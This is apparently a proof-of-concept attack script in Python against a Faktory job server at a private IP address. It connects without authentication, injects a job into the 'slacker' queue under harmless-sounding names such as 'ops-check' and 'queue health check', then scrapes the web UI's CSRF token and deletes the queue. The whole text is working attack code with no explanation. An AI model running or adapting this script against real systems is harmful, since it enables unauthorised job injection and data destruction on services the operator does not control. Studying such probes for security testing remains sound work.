import socket, json, time, re, urllib.request, urllib.parse, http.cookiejar, uuid, hashlib, html

HOST='172.16.1.19'; Q='slacker'
def rl(s):
    d=b''
    while not d.endswith(b'\n'):
        c=s.recv(1)
        if not c: break
        d+=c
    return d

# --- Faktory 7419: unauthenticated HELLO + PUSH ---
s=socket.create_connection((HOST,7419),timeout=8)
print('GREET', rl(s))
hello={"hostname":"ops-check","wid":"probe-%s"%uuid.uuid4().hex[:8],"pid":1,"labels":[],"v":2}
s.sendall(('HELLO '+json.dumps(hello)+'\r\n').encode())
print('HELLO_RESP', rl(s))
jid=uuid.uuid4().hex[:24]
job={"jid":jid,"jobtype":"NOOP","args":[{"note":"queue health check"}],"queue":Q,"created_at":time.strftime('%Y-%m-%dT%H:%M:%S.000Z', time.gmtime()),"retry":0}
s.sendall(('PUSH '+json.dumps(job)+'\r\n').encode())
print('PUSH_RESP', rl(s), 'jid', jid)
s.sendall(b'INFO\r\n'); ln=rl(s); print('INFO_HDR', ln[:40])
s.close()

# --- WebUI verify + clear ---
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def page(p):
    r=op.open('http://%s:7420%s'%(HOST,p), timeout=10)
    return r.status, r.read().decode('utf8','replace')
st,b=page('/queues')
def row(b):
    m=re.search(r'<tr[^>]*>\s*<td>\s*<a href="/queues/%s".*?</tr>'%Q, b, re.S)
    if not m: return 'NOROW'
    t=re.sub(r'\s+',' ', html.unescape(re.sub(r'<[^>]+>',' ', m.group(0)))).strip()
    return t[:120]
print('AFTER_PUSH_ROW', row(b))
tok=re.search(r'name="csrf_token" value="([^"]+)"', b)
tok=tok.group(1) if tok else ''
print('CSRF_LEN', len(tok), 'CK', [c.name for c in cj])
data=urllib.parse.urlencode({'action':'delete','csrf_token':tok}).encode()
req=urllib.request.Request('http://%s:7420/queues/%s'%(HOST,Q), data=data, headers={'Content-Type':'application/x-www-form-urlencoded'})
try:
    r=op.open(req, timeout=10); print('CLEAR_STATUS', r.status, len(r.read()))
except Exception as e:
    print('CLEAR_EXC', repr(e)[:200])
st,b2=page('/queues')
print('AFTER_CLEAR_ROW', row(b2))
